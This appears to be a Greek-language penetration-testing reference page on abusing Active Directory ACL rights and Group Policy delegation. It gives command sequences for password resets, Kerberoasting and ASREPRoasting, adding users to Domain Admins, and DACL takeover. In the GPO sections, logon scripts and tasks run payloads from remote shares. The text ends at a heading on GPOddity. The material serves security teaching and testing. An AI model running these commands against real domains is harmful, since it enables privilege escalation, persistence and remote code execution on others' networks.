# <span class="translation-source-anchor" id="abusing-active-directory-aclsaces"></span>Κατάχρηση ACL/ACE του Active Directory

{{#include ../../../banners/hacktricks-training.md}}

**Αυτή η σελίδα αποτελεί κυρίως σύνοψη των τεχνικών από** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces) **και** [**https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)**. Για περισσότερες λεπτομέρειες, δείτε τα αρχικά άρθρα.**<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## BadSuccessor


{{#ref}}
BadSuccessor.md
{{#endref}}

Για κατάχρηση ACL σε διαγραμμένα αντικείμενα και επαναφορά λογαριασμών, δείτε την [επαναφορά από τον Κάδο Ανακύκλωσης AD](../privileged-groups-and-token-privileges.md#reanimating-a-deleted-account-through-delegated-acls).

## <span class="translation-source-anchor" id="genericall-rights-on-user"></span>**Δικαιώματα GenericAll σε χρήστη**

Αυτό το προνόμιο παρέχει στον εισβολέα πλήρη έλεγχο ενός λογαριασμού χρήστη-στόχου. Μόλις επιβεβαιωθούν τα δικαιώματα `GenericAll` με την εντολή `Get-ObjectAcl`, ο εισβολέας μπορεί να:

- **Αλλάξει τον κωδικό πρόσβασης του στόχου**: Χρησιμοποιώντας το `net user <username> <password> /domain`, ο εισβολέας μπορεί να επαναφέρει τον κωδικό πρόσβασης του χρήστη.
- Από Linux, μπορείτε να κάνετε το ίδιο μέσω SAMR με το Samba `net rpc`:<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Reset target user's password over SAMR from Linux
net rpc password <samAccountName> '<NewPass>' -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

- **Αν ο λογαριασμός είναι απενεργοποιημένος, απαλείψτε τη σημαία UAC**: Το `GenericAll` επιτρέπει την τροποποίηση του `userAccountControl`. Από Linux, το BloodyAD μπορεί να αφαιρέσει τη σημαία `ACCOUNTDISABLE`:<sup>[[8]](#references)[[10]](#references)</sup>

```bash
bloodyAD --host <dc_fqdn> -d <domain> -u <user> -p '<pass>' remove uac <samAccountName> -f ACCOUNTDISABLE
```

- **Στοχευμένο Kerberoasting**: Εκχωρήστε ένα SPN στον λογαριασμό του χρήστη ώστε να μπορεί να γίνει kerberoasting και, στη συνέχεια, χρησιμοποιήστε τα Rubeus και targetedKerberoast.py για να εξαγάγετε και να επιχειρήσετε να σπάσετε τα hash του ticket-granting ticket (TGT).

```bash
Set-DomainObject -Credential $creds -Identity <username> -Set @{serviceprincipalname="fake/NOTHING"}
.\Rubeus.exe kerberoast /user:<username> /nowrap
Set-DomainObject -Credential $creds -Identity <username> -Clear serviceprincipalname -Verbose
```

- **Στοχευμένο ASREPRoasting**: Απενεργοποιήστε τον προέλεγχο ταυτότητας για τον χρήστη, καθιστώντας τον λογαριασμό του ευάλωτο σε ASREPRoasting.

```bash
Set-DomainObject -Identity <username> -XOR @{UserAccountControl=4194304}
```

- **Διαπιστευτήρια σκιάς / σύνδεσμος διαπιστευτηρίου κλειδιού**: Με δικαιώματα `GenericAll` σε έναν χρήστη, μπορείτε να προσθέσετε ένα διαπιστευτήριο βασισμένο σε πιστοποιητικό και να ταυτοποιηθείτε ως αυτός χωρίς να αλλάξετε τον κωδικό πρόσβασής του. Δείτε:

{{#ref}}
shadow-credentials.md
{{#endref}}

## <span class="translation-source-anchor" id="genericall-rights-on-group"></span>**Δικαιώματα GenericAll σε ομάδα**

Αυτό το προνόμιο επιτρέπει στον εισβολέα να χειρίζεται τις συμμετοχές σε ομάδες, εφόσον έχει δικαιώματα `GenericAll` σε μια ομάδα όπως η `Domain Admins`. Αφού εντοπίσει το διακεκριμένο όνομα της ομάδας με το `Get-NetGroup`, ο εισβολέας μπορεί να:

- **Προσθέσει τον εαυτό του στην ομάδα Domain Admins**: Αυτό μπορεί να γίνει με άμεσες εντολές ή με τη χρήση ενοτήτων όπως το Active Directory ή το PowerSploit.

```bash
net group "domain admins" spotless /add /domain
Add-ADGroupMember -Identity "domain admins" -Members spotless
Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"
```

- Από Linux μπορείτε επίσης να αξιοποιήσετε το BloodyAD για να προσθέσετε τον εαυτό σας σε οποιαδήποτε ομάδα, όταν διαθέτετε δικαιώματα GenericAll/Write για τη συμμετοχή σε αυτή. Αν η ομάδα-στόχος είναι ένθετη στην ομάδα «Remote Management Users», θα αποκτήσετε αμέσως πρόσβαση WinRM σε κεντρικούς υπολογιστές που αναγνωρίζουν αυτή την ομάδα:<sup>[[8]](#references)</sup>

```bash
# Linux tooling example (BloodyAD) to add yourself to a target group
bloodyAD --host <dc-fqdn> -d <domain> -u <user> -p '<pass>' add groupMember "<Target Group>" <user>

# If the target group is member of "Remote Management Users", WinRM becomes available
netexec winrm <dc-fqdn> -u <user> -p '<pass>'
```

## <span class="translation-source-anchor" id="genericall--genericwrite--write-on-computeruser"></span>**GenericAll / GenericWrite / Write σε υπολογιστή/χρήστη**

Η κατοχή αυτών των προνομίων σε ένα αντικείμενο υπολογιστή ή έναν λογαριασμό χρήστη επιτρέπει:

- **Περιορισμένη εκχώρηση βάσει πόρων Kerberos**: Επιτρέπει την ανάληψη του ελέγχου ενός αντικειμένου υπολογιστή.
- **Διαπιστευτήρια σκιάς**: Χρησιμοποιήστε αυτή την τεχνική για να υποδυθείτε έναν λογαριασμό υπολογιστή ή χρήστη, αξιοποιώντας τα προνόμια δημιουργίας διαπιστευτηρίων σκιάς.

## <span class="translation-source-anchor" id="moving-an-object-into-inherited-ou-permissions"></span>Μετακίνηση ενός αντικειμένου σε OU με δικαιώματα που κληρονομούνται

Μια διαδρομή μπορεί να συνδυάζει **δικαιώματα μετακίνησης ενός λογαριασμού** με **δικαιώματα εγγραφής που κληρονομούνται από μια OU προορισμού**, ακόμη κι όταν κανένα από τα δύο principal δεν μπορεί αρχικά να τροποποιήσει τα ευαίσθητα χαρακτηριστικά του λογαριασμού. Επαληθεύστε τα δικαιώματα μετακίνησης του αντικειμένου προέλευσης και το `CreateChild` στον προορισμό, μετακινήστε το αντικείμενο και, στη συνέχεια, ελέγξτε ξανά την αποτελεσματική DACL του. Για παράδειγμα, το `Set-DomainObjectDN -Identity <user> -DestinationDN 'OU=<destination>,DC=<domain>,DC=<tld>'` του powerview.py μετακινεί τον χρήστη· έπειτα, μια ελεγχόμενη ομάδα με κληρονομημένο `GenericWrite` σε αυτό το OU μπορεί να προσθέσει ένα [διαπιστευτήριο σκιάς](shadow-credentials.md). Η μετακίνηση από μόνη της δεν δημιουργεί το κληρονομημένο δικαίωμα.<sup>[[18]](#references)</sup>

Αν έχετε `GenericAll` σε ένα OU, αλλά δεν υπάρχει κατάλληλο κληρονομημένο ACE, το `bloodyAD --host <dc> -d <domain> -k add genericAll 'OU=<destination>,DC=<domain>,DC=<tld>' <controlled-user>` μπορεί να προσθέσει ένα για τους απογόνους του. Ελέγξτε ξεχωριστά τον λογαριασμό-στόχο: **στους λογαριασμούς που προστατεύονται από το AdminSDHolder είναι απενεργοποιημένη η κληρονόμηση**, επομένως ένα ACE του OU μπορεί να επηρεάζει τους απλούς χρήστες, αλλά να μην έχει αποτέλεσμα σε έναν προστατευμένο χρήστη. Δείτε τα [AdminSDHolder και SDProp](../privileged-groups-and-token-privileges.md#adminsdholder-group).<sup>[[18]](#references)</sup>

Υπάρχει ξεχωριστή οδός κατάχρησης όταν ένα προνομιούχο προγραμματισμένο σενάριο εκκαθάρισης επιλέγει OU με βάση ACE που επηρεάζονται από τον επιτιθέμενο και, στη συνέχεια, εκτελεί τις εντολές `Set-ADObject -Clear adminCount` **και** `$acl.SetAccessRuleProtection($False, $False)` στους απογόνους τους. Αν μπορείτε να τροποποιήσετε την DACL του OU, παραχωρήστε στην ομάδα που ελέγχει το σενάριο το απαιτούμενο ACE `ExtendedRight` ή `GenericAll`· επαληθεύστε ξεχωριστά ότι μπορείτε να εκκινήσετε την εργασία. Στη συνέχεια, η προνομιούχα εργασία μπορεί να αποκαταστήσει την κληρονόμηση σε έναν προηγουμένως προστατευμένο λογαριασμό, επιτρέποντας την εφαρμογή του ACE του OU. Επιβεβαιώστε το ακριβές σενάριο, το δικαίωμα ενεργοποίησης και την DACL που προκύπτει· η εκκαθάριση του `adminCount` από μόνη της δεν ενεργοποιεί ξανά την κληρονόμηση, ενώ το SDProp μπορεί να επαναφέρει την προστασία σε λογαριασμούς που παραμένουν σε προστατευμένες ομάδες.<sup>[[18]](#references)</sup>

## <span class="translation-source-anchor" id="writeproperty-on-group"></span>**WriteProperty σε ομάδα**

Αν ένας χρήστης έχει δικαιώματα `WriteProperty` σε όλα τα αντικείμενα μιας συγκεκριμένης ομάδας (π.χ. `Domain Admins`), μπορεί να:

- **Προσθέσει τον εαυτό του στην ομάδα Domain Admins**: Αυτό επιτυγχάνεται συνδυάζοντας τις εντολές `net user` και `Add-NetGroupUser` και επιτρέπει την κλιμάκωση προνομίων εντός του τομέα.

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="self-self-membership-on-group"></span>**Self (αυτοσυμμετοχή) σε ομάδα**

Αυτό το προνόμιο επιτρέπει στους επιτιθέμενους να προσθέτουν τον εαυτό τους σε συγκεκριμένες ομάδες, όπως την `Domain Admins`, χρησιμοποιώντας εντολές που τροποποιούν απευθείας τη συμμετοχή στην ομάδα. Η ακόλουθη ακολουθία εντολών επιτρέπει την αυτοπροσθήκη:

```bash
net user spotless /domain; Add-NetGroupUser -UserName spotless -GroupName "domain admins" -Domain "offense.local"; net user spotless /domain
```

## <span class="translation-source-anchor" id="writeproperty-self-membership"></span>**WriteProperty (αυτοσυμμετοχή)**

Παρόμοιο προνόμιο, το οποίο επιτρέπει στους επιτιθέμενους να προσθέτουν απευθείας τον εαυτό τους σε ομάδες τροποποιώντας τις ιδιότητές τους, εφόσον έχουν το δικαίωμα `WriteProperty` σε αυτές τις ομάδες. Η επιβεβαίωση και η εκτέλεση αυτού του προνομίου γίνονται με:

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
net group "domain admins" spotless /add /domain
```

## **ForceChangePassword**

Η κατοχή του `ExtendedRight` σε έναν χρήστη για το `User-Force-Change-Password` επιτρέπει την επαναφορά του κωδικού πρόσβασης χωρίς να είναι γνωστός ο τρέχων κωδικός. Η επαλήθευση αυτού του δικαιώματος και η εκμετάλλευσή του μπορούν να γίνουν μέσω PowerShell ή εναλλακτικών εργαλείων γραμμής εντολών, με διάφορες μεθόδους επαναφοράς του κωδικού πρόσβασης ενός χρήστη, συμπεριλαμβανομένων διαδραστικών συνεδριών και μονογραμμικών εντολών για μη διαδραστικά περιβάλλοντα. Οι εντολές κυμαίνονται από απλές κλήσεις PowerShell έως τη χρήση του `rpcclient` σε Linux, αναδεικνύοντας την ευελιξία των διανυσμάτων επίθεσης.

```bash
Get-ObjectAcl -SamAccountName delegate -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainUserPassword -Identity delegate -Verbose
Set-DomainUserPassword -Identity delegate -AccountPassword (ConvertTo-SecureString '123456' -AsPlainText -Force) -Verbose
```

```bash
rpcclient -U KnownUsername 10.10.10.192
> setuserinfo2 UsernameChange 23 'ComplexP4ssw0rd!'
```

## <span class="translation-source-anchor" id="writeowner-on-group"></span>**WriteOwner σε ομάδα**

Αν ένας επιτιθέμενος διαπιστώσει ότι έχει δικαιώματα `WriteOwner` σε μια ομάδα, μπορεί να αλλάξει τον κάτοχο της ομάδας και να ορίσει τον εαυτό του. Αυτό έχει ιδιαίτερα σημαντικές συνέπειες όταν η εν λόγω ομάδα είναι η `Domain Admins`, καθώς η αλλαγή του κατόχου επιτρέπει ευρύτερο έλεγχο των ιδιοτήτων και της συμμετοχής στην ομάδα. Η διαδικασία περιλαμβάνει τον εντοπισμό του σωστού αντικειμένου μέσω της `Get-ObjectAcl` και στη συνέχεια τη χρήση της `Set-DomainObjectOwner` για την τροποποίηση του κατόχου, είτε με SID είτε με όνομα.

```bash
Get-ObjectAcl -ResolveGUIDs | ? {$_.objectdn -eq "CN=Domain Admins,CN=Users,DC=offense,DC=local" -and $_.IdentityReference -eq "OFFENSE\spotless"}
Set-DomainObjectOwner -Identity S-1-5-21-2552734371-813931464-1050690807-512 -OwnerIdentity "spotless" -Verbose
Set-DomainObjectOwner -Identity Herman -OwnerIdentity nico
```

## <span class="translation-source-anchor" id="genericwrite-on-user"></span>**GenericWrite σε χρήστη**

Αυτή η άδεια επιτρέπει σε έναν εισβολέα να τροποποιήσει τις ιδιότητες χρήστη. Συγκεκριμένα, με πρόσβαση `GenericWrite`, ο εισβολέας μπορεί να αλλάξει τη διαδρομή της δέσμης ενεργειών σύνδεσης ενός χρήστη, ώστε να εκτελείται μια κακόβουλη δέσμη ενεργειών κατά τη σύνδεσή του. Αυτό επιτυγχάνεται με τη χρήση της εντολής `Set-ADObject` για την ενημέρωση της ιδιότητας `scriptpath` του χρήστη-στόχου, ώστε να δείχνει στη δέσμη ενεργειών του εισβολέα.

```bash
Set-ADObject -SamAccountName delegate -PropertyName scriptpath -PropertyValue "\\10.0.0.5\totallyLegitScript.ps1"
```

Μπορεί να αρκεί ένα πιο περιορισμένο ACE `WriteProperty`, με πεδίο εφαρμογής το [χαρακτηριστικό `scriptPath` του χρήστη](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-ada3/c640630e-23ff-44e7-886f-16df9574039e)· δεν απαιτείται το `GenericWrite`. Συνδυάστε αυτό το δικαίωμα στο χαρακτηριστικό με μια εγγράψιμη δέσμη ενεργειών κάτω από το `SYSVOL\<domain>\scripts` ή το δέντρο `NETLOGON` του τομέα και, στη συνέχεια, αξιολογήστε αν είναι πιθανό ο χρήστης-στόχος να συνδεθεί και να φτάσει στη δέσμη ενεργειών. Η δέσμη ενεργειών εκτελείται στο πλαίσιο του συγκεκριμένου χρήστη κατά τη σύνδεση. Ελέγξτε ξεχωριστά τις αποτελεσματικές ACL του AD και των αρχείων/κοινόχρηστων στοιχείων· ένα αντίστοιχο ACE Allow ή ένας εγγράψιμος κατάλογος από μόνος του δεν τεκμηριώνει ολόκληρη τη διαδρομή.

## <span class="translation-source-anchor" id="genericwrite-on-group"></span>**GenericWrite σε ομάδα**

Με αυτό το προνόμιο, οι εισβολείς μπορούν να χειραγωγήσουν τη συμμετοχή σε ομάδες, για παράδειγμα προσθέτοντας τους εαυτούς τους ή άλλους χρήστες σε συγκεκριμένες ομάδες. Η διαδικασία περιλαμβάνει τη δημιουργία ενός αντικειμένου διαπιστευτηρίων, τη χρήση του για την προσθήκη ή την αφαίρεση χρηστών από μια ομάδα και την επαλήθευση των αλλαγών συμμετοχής με εντολές PowerShell.

```bash
$pwd = ConvertTo-SecureString 'JustAWeirdPwd!$' -AsPlainText -Force
$creds = New-Object System.Management.Automation.PSCredential('DOMAIN\username', $pwd)
Add-DomainGroupMember -Credential $creds -Identity 'Group Name' -Members 'username' -Verbose
Get-DomainGroupMember -Identity "Group Name" | Select MemberName
Remove-DomainGroupMember -Credential $creds -Identity "Group Name" -Members 'username' -Verbose
```

- Από Linux, το Samba `net` μπορεί να προσθέσει/αφαιρέσει μέλη όταν έχετε `GenericWrite` στην ομάδα (χρήσιμο όταν δεν είναι διαθέσιμα τα PowerShell/RSAT):<sup>[[9]](#references)[[10]](#references)</sup>

```bash
# Add yourself to the target group via SAMR
net rpc group addmem "<Group Name>" <user> -U <domain>/<user>%'<pass>' -S <dc_fqdn>
# Verify current members
net rpc group members "<Group Name>" -U <domain>/<user>%'<pass>' -S <dc_fqdn>
```

## **WriteDACL + WriteOwner**

Η κατοχή ενός αντικειμένου AD και τα προνόμια `WriteDACL` σε αυτό επιτρέπουν σε έναν εισβολέα να εκχωρήσει στον εαυτό του προνόμια `GenericAll` για το αντικείμενο. Αυτό επιτυγχάνεται μέσω χειρισμού του ADSI, παρέχοντας πλήρη έλεγχο του αντικειμένου και τη δυνατότητα τροποποίησης της συμμετοχής του σε ομάδες. Παρόλα αυτά, υπάρχουν περιορισμοί όταν επιχειρείται η εκμετάλλευση αυτών των προνομίων με τα cmdlet `Set-Acl` / `Get-Acl` της λειτουργικής μονάδας Active Directory.<sup>[[4]](#references)[[7]](#references)</sup>

```bash
$ADSI = [ADSI]"LDAP://CN=test,CN=Users,DC=offense,DC=local"
$IdentityReference = (New-Object System.Security.Principal.NTAccount("spotless")).Translate([System.Security.Principal.SecurityIdentifier])
$ACE = New-Object System.DirectoryServices.ActiveDirectoryAccessRule $IdentityReference,"GenericAll","Allow"
$ADSI.psbase.ObjectSecurity.SetAccessRule($ACE)
$ADSI.psbase.commitchanges()
```

### <span class="translation-source-anchor" id="writedaclwriteowner-quick-takeover-powerview"></span>Γρήγορη ανάληψη ελέγχου με WriteDACL/WriteOwner (PowerView)

Όταν έχετε `WriteOwner` και `WriteDacl` σε έναν χρήστη ή έναν λογαριασμό υπηρεσίας, μπορείτε να αποκτήσετε πλήρη έλεγχο και να επαναφέρετε τον κωδικό πρόσβασής του χρησιμοποιώντας το PowerView, χωρίς να γνωρίζετε τον παλιό κωδικό πρόσβασης:

```powershell
# Load PowerView
. .\PowerView.ps1

# Grant yourself full control over the target object (adds GenericAll in the DACL)
Add-DomainObjectAcl -Rights All -TargetIdentity <TargetUserOrDN> -PrincipalIdentity <YouOrYourGroup> -Verbose

# Set a new password for the target principal
$cred = ConvertTo-SecureString 'P@ssw0rd!2025#' -AsPlainText -Force
Set-DomainUserPassword -Identity <TargetUser> -AccountPassword $cred -Verbose
```

Notes:
- Ίσως χρειαστεί πρώτα να αλλάξετε τον κάτοχο σε εσάς, αν έχετε μόνο `WriteOwner`:

```powershell
Set-DomainObjectOwner -Identity <TargetUser> -OwnerIdentity <You>
```

- Επαληθεύστε την πρόσβαση μέσω οποιουδήποτε πρωτοκόλλου (SMB/LDAP/RDP/WinRM) μετά την επαναφορά του κωδικού πρόσβασης.

## <span class="translation-source-anchor" id="replication-on-the-domain-dcsync"></span>**Αναπαραγωγή στον τομέα (DCSync)**

Η επίθεση DCSync αξιοποιεί συγκεκριμένα δικαιώματα αναπαραγωγής στον τομέα για να μιμηθεί έναν ελεγκτή τομέα και να συγχρονίσει δεδομένα, συμπεριλαμβανομένων των διαπιστευτηρίων χρηστών. Αυτή η ισχυρή τεχνική απαιτεί δικαιώματα όπως το `DS-Replication-Get-Changes`, επιτρέποντας στους εισβολείς να εξαγάγουν ευαίσθητες πληροφορίες από το περιβάλλον AD χωρίς άμεση πρόσβαση σε έναν ελεγκτή τομέα.<sup>[[5]](#references)</sup> [**Μάθετε περισσότερα για την επίθεση DCSync εδώ.**](../dcsync.md)

## Εκχώρηση GPO <a href="#gpo-delegation" id="gpo-delegation"></a>

### <span class="translation-source-anchor" id="gpo-delegation-1"></span>Ανάθεση GPO

Η εκχωρημένη πρόσβαση για τη διαχείριση αντικειμένων πολιτικής ομάδας (GPO) μπορεί να ενέχει σημαντικούς κινδύνους ασφαλείας. Για παράδειγμα, αν σε έναν χρήστη όπως ο `offense\spotless` εκχωρηθούν δικαιώματα διαχείρισης GPO, μπορεί να έχει προνόμια όπως **WriteProperty**, **WriteDacl** και **WriteOwner**. Αυτά τα δικαιώματα μπορούν να αξιοποιηθούν καταχρηστικά για κακόβουλους σκοπούς, όπως εντοπίζεται με το PowerView: `bash Get-ObjectAcl -ResolveGUIDs | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enumerate-gpo-permissions"></span>Απαρίθμηση δικαιωμάτων GPO

Για τον εντοπισμό εσφαλμένα διαμορφωμένων GPO, μπορούν να συνδυαστούν τα cmdlet του PowerSploit. Έτσι είναι δυνατός ο εντοπισμός των GPO που ένας συγκεκριμένος χρήστης έχει δικαίωμα να διαχειρίζεται: `powershell Get-NetGPO | %{Get-ObjectAcl -ResolveGUIDs -Name $_.Name} | ? {$_.IdentityReference -eq "OFFENSE\spotless"}`

**Υπολογιστές στους οποίους εφαρμόζεται μια συγκεκριμένη πολιτική**: Είναι δυνατός ο εντοπισμός των υπολογιστών στους οποίους εφαρμόζεται ένα συγκεκριμένο GPO, ώστε να γίνει κατανοητή η έκταση των πιθανών επιπτώσεων. `powershell Get-NetOU -GUID "{DDC640FF-634A-4442-BC2E-C05EED132F0C}" | % {Get-NetComputer -ADSpath $_}`

**Πολιτικές που εφαρμόζονται σε έναν συγκεκριμένο υπολογιστή**: Για να δείτε ποιες πολιτικές εφαρμόζονται σε έναν συγκεκριμένο υπολογιστή, μπορείτε να χρησιμοποιήσετε εντολές όπως η `Get-DomainGPO`.

**Μονάδες OU στις οποίες εφαρμόζεται μια συγκεκριμένη πολιτική**: Ο εντοπισμός των οργανωτικών μονάδων (OU) που επηρεάζονται από μια συγκεκριμένη πολιτική μπορεί να γίνει με τη χρήση της `Get-DomainOU`.

Μπορείτε επίσης να χρησιμοποιήσετε το εργαλείο [**GPOHound**](https://github.com/cogiceo/GPOHound) για να απαριθμήσετε GPO και να εντοπίσετε προβλήματα σε αυτά.

### <span class="translation-source-anchor" id="abuse-gpo---new-gpoimmediatetask"></span>Κατάχρηση GPO - New-GPOImmediateTask

Τα εσφαλμένα διαμορφωμένα GPO μπορούν να αξιοποιηθούν για την εκτέλεση κώδικα, για παράδειγμα, με τη δημιουργία μιας άμεσης προγραμματισμένης εργασίας. Αυτό μπορεί να γίνει για την προσθήκη ενός χρήστη στην ομάδα τοπικών διαχειριστών των επηρεαζόμενων υπολογιστών, αυξάνοντας σημαντικά τα προνόμιά του:

```bash
New-GPOImmediateTask -TaskName evilTask -Command cmd -CommandArguments "/c net localgroup administrators spotless /add" -GPODisplayName "Misconfigured Policy" -Verbose -Force
```

### <span class="translation-source-anchor" id="grouppolicy-module---abuse-gpo"></span>Λειτουργική μονάδα GroupPolicy - Κατάχρηση GPO

Η λειτουργική μονάδα GroupPolicy, εφόσον είναι εγκατεστημένη, επιτρέπει τη δημιουργία και τη σύνδεση νέων GPO, καθώς και τον ορισμό προτιμήσεων, όπως τιμές μητρώου, για την εκτέλεση κερκόπορτων στους επηρεαζόμενους υπολογιστές. Αυτή η μέθοδος απαιτεί την ενημέρωση του GPO και τη σύνδεση ενός χρήστη στον υπολογιστή για να εκτελεστεί:

```bash
New-GPO -Name "Evil GPO" | New-GPLink -Target "OU=Workstations,DC=dev,DC=domain,DC=io"
Set-GPPrefRegistryValue -Name "Evil GPO" -Context Computer -Action Create -Key "HKLM\Software\Microsoft\Windows\CurrentVersion\Run" -ValueName "Updater" -Value "%COMSPEC% /b /c start /b /min \\dc-2\software\pivot.exe" -Type ExpandString
```

### <span class="translation-source-anchor" id="sharpgpoabuse---abuse-gpo"></span>SharpGPOAbuse - Κατάχρηση GPO

Το SharpGPOAbuse παρέχει έναν τρόπο κατάχρησης υφιστάμενων GPO, προσθέτοντας εργασίες ή τροποποιώντας ρυθμίσεις χωρίς να χρειάζεται να δημιουργηθούν νέα GPO. Αυτό το εργαλείο απαιτεί την τροποποίηση υφιστάμενων GPO ή τη χρήση εργαλείων RSAT για τη δημιουργία νέων πριν από την εφαρμογή των αλλαγών:

```bash
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Install Updates" --Author NT AUTHORITY\SYSTEM --Command "cmd.exe" --Arguments "/c \\dc-2\software\pivot.exe" --GPOName "PowerShell Logging"
```

### <span class="translation-source-anchor" id="force-policy-update"></span>Εξαναγκασμός ενημέρωσης πολιτικής

Οι ενημερώσεις GPO πραγματοποιούνται συνήθως περίπου κάθε 90 λεπτά. Για την επίσπευση αυτής της διαδικασίας, ειδικά μετά την εφαρμογή μιας αλλαγής, μπορεί να χρησιμοποιηθεί η εντολή `gpupdate /force` στον υπολογιστή-στόχο, ώστε να εξαναγκαστεί άμεση ενημέρωση πολιτικής. Αυτή η εντολή διασφαλίζει ότι τυχόν τροποποιήσεις στα GPO εφαρμόζονται χωρίς να χρειάζεται να περιμένετε τον επόμενο αυτόματο κύκλο ενημέρωσης.

### <span class="translation-source-anchor" id="under-the-hood"></span>Σε βάθος

Κατά την επιθεώρηση των προγραμματισμένων εργασιών για ένα συγκεκριμένο GPO, όπως το `Misconfigured Policy`, μπορεί να επιβεβαιωθεί η προσθήκη εργασιών όπως η `evilTask`. Αυτές οι εργασίες δημιουργούνται μέσω σεναρίων ή εργαλείων γραμμής εντολών με σκοπό την τροποποίηση της συμπεριφοράς του συστήματος ή την κλιμάκωση προνομίων.

Η δομή της εργασίας, όπως φαίνεται στο αρχείο διαμόρφωσης XML που δημιουργείται από το `New-GPOImmediateTask`, περιγράφει τις λεπτομέρειες της προγραμματισμένης εργασίας, συμπεριλαμβανομένης της εντολής που θα εκτελεστεί και των ενεργοποιητών της. Αυτό το αρχείο δείχνει πώς ορίζονται και διαχειρίζονται οι προγραμματισμένες εργασίες μέσα στα GPO, παρέχοντας έναν τρόπο εκτέλεσης αυθαίρετων εντολών ή σεναρίων στο πλαίσιο της εφαρμογής πολιτικών.

### <span class="translation-source-anchor" id="users-and-groups"></span>Χρήστες και ομάδες

Τα GPO επιτρέπουν επίσης τον χειρισμό των συμμετοχών χρηστών και ομάδων στα συστήματα-στόχους. Με την απευθείας επεξεργασία των αρχείων πολιτικής «Χρήστες και ομάδες», οι εισβολείς μπορούν να προσθέσουν χρήστες σε προνομιούχες ομάδες, όπως την τοπική ομάδα `administrators`. Αυτό είναι δυνατό μέσω της εκχώρησης δικαιωμάτων διαχείρισης GPO, τα οποία επιτρέπουν την τροποποίηση των αρχείων πολιτικής ώστε να συμπεριλάβουν νέους χρήστες ή να αλλάξουν τις συμμετοχές σε ομάδες.

Το αρχείο διαμόρφωσης XML για τους Χρήστες και τις Ομάδες περιγράφει τον τρόπο υλοποίησης αυτών των αλλαγών. Με την προσθήκη εγγραφών σε αυτό το αρχείο, μπορούν να εκχωρηθούν αυξημένα δικαιώματα σε συγκεκριμένους χρήστες σε όλα τα επηρεαζόμενα συστήματα. Αυτή η μέθοδος προσφέρει έναν άμεσο τρόπο κλιμάκωσης προνομίων μέσω χειρισμού GPO.

Για ρυθμίσεις ασφαλείας, όπως η συμμετοχή σε τοπικές ομάδες και τα δικαιώματα χρηστών, ελέγξτε επίσης το εφαρμοσμένο πρότυπο GPO στη διαδρομή `Machine\Microsoft\Windows NT\SecEdit\GptTmpl.inf` και τη λίστα ACL του καταλόγου `SecEdit`. Ένας κατάλογος ή ένα αρχείο με δυνατότητα εγγραφής αποτελεί ένδειξη προς διερεύνηση: η αποτελεσματική πρόσβαση στο κοινόχρηστο στοιχείο SYSVOL, οι κανόνες άρνησης και οι κληρονομημένες ACL, τα δικαιώματα του κοντέινερ Group Policy, το εύρος εφαρμογής της πολιτικής και η ανανέωση από τον υπολογιστή-πελάτη εξακολουθούν να καθορίζουν αν μια αλλαγή μπορεί να εφαρμοστεί. Η συμμετοχή σε μια ομάδα με όνομα «GPO Managers» από μόνη της δεν αποδεικνύει δικαιώματα επεξεργασίας. [Η Microsoft τεκμηριώνει αυτήν τη διαδρομή προτύπου και τον διαχωρισμό μεταξύ κοντέινερ και προτύπου Group Policy.](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/a600273b-75fc-4ce7-a1a3-ae221e102e91)

Επιπλέον, μπορούν να εξεταστούν και άλλες μέθοδοι εκτέλεσης κώδικα ή διατήρησης της παραμονής, όπως η αξιοποίηση σεναρίων σύνδεσης/αποσύνδεσης, η τροποποίηση κλειδιών μητρώου για αυτόματη εκτέλεση, η εγκατάσταση λογισμικού μέσω αρχείων .msi ή η επεξεργασία διαμορφώσεων υπηρεσιών. Αυτές οι τεχνικές προσφέρουν διάφορους τρόπους διατήρησης της πρόσβασης και ελέγχου των συστημάτων-στόχων μέσω της κατάχρησης των GPO.

### <span class="translation-source-anchor" id="redirecting-gpcgpt-retrieval-to-authenticated-rogue-services"></span>Ανακατεύθυνση της ανάκτησης GPC/GPT σε πιστοποιημένες κακόβουλες υπηρεσίες

Ένα GPO αποτελείται από ένα LDAP **Group Policy Container (GPC)** με μεταδεδομένα και ένα **Group Policy Template (GPT)** που φιλοξενείται μέσω SMB και περιέχει τα αρχεία πολιτικής. Κατά την ανανέωση, ο υπολογιστής-πελάτης ακολουθεί το `gPLink` του κοντέινερ, διαβάζει το GPC στο οποίο παραπέμπει και το `gPCFileSysPath` του και, στη συνέχεια, λαμβάνει το GPT από αυτήν τη διαδρομή UNC. Κατά συνέπεια, η πρόσβαση εγγραφής είτε στο ίδιο το GPC είτε στο `gPLink` μιας OU, τοποθεσίας ή τομέα μπορεί να αξιοποιηθεί για την εκτέλεση πολιτικών με αυξημένα δικαιώματα.<sup>[[12]](#references)[[13]](#references)[[14]](#references)[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gpcfilesyspath-poisoning-with-gpoddity"></span>Δηλητηρίαση του `gPCFileSysPath` με το GPOddity

